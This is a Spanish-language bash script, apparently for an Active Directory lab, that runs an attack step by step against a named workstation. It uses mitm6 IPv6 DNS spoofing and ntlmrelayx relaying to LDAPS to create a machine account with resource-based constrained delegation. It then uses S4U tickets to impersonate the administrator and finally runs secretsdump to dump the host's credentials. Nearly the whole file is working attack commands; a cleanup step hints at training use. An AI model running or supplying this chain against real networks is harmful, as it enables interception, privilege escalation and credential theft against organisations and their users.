#!/usr/bin/env bash
# run-attack.sh  (Kali) -- mitm6 + relay a LDAPS + RBCD + S4U contra una estacion.
# Uso: ./run-attack.sh <victima, p. ej. ws01> [interfaz]
V="${1:?nombre corto de la victima, p. ej. ws01}"; IF="${2:-eth0}"; DC=10.0.2.5
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
otra_terminal 1 "ntlmrelayx: -6 escucha en IPv6, sirve WPAD (-wh) y retransmite a LDAPS con --delegate-access" \
  "impacket-ntlmrelayx -6 -t ldaps://$DC -wh wpad.corp.local --delegate-access"
otra_terminal 2 "mitm6: contesta al DHCPv6 y se pone de DNS IPv6 de las victimas (solo para corp.local)" \
  "sudo mitm6 -d corp.local -i $IF"
echo; echo "[3] En $V: ipconfig /renew6 (o reiniciala) y abre Edge. En ntlmrelayx debe salir:"
echo "    'Adding new computer with username: XXXXXXXX\$ and password: ...' y"
echo "    'Delegation rights modified successfully! XXXXXXXX\$ can now impersonate users on ${V^^}\$'"
echo "    Para mitm6 (Ctrl+C) en cuanto lo tengas."
read -rp "    Equipo creado (con \$): " EQ; read -rp "    Su contrasena: " EQP
paso 4 "S4U2self + S4U2proxy: ticket cifs/$V 'como Administrador' con el equipo creado" \
  "impacket-getST -spn cifs/$V.corp.local -impersonate Administrador -dc-ip $DC 'corp.local/$EQ:$EQP'"
paso 5 "Con el ticket, volcar las credenciales de $V ($V.corp.local debe resolver: DNS del DC o /etc/hosts)" \
  "export KRB5CCNAME='Administrador@cifs_$V.corp.local@CORP.LOCAL.ccache'; impacket-secretsdump -k -no-pass $V.corp.local"
echo; echo "[R] En el DC: cleanup.ps1 -Victima ${V^^} -Equipo ${EQ%\$}"
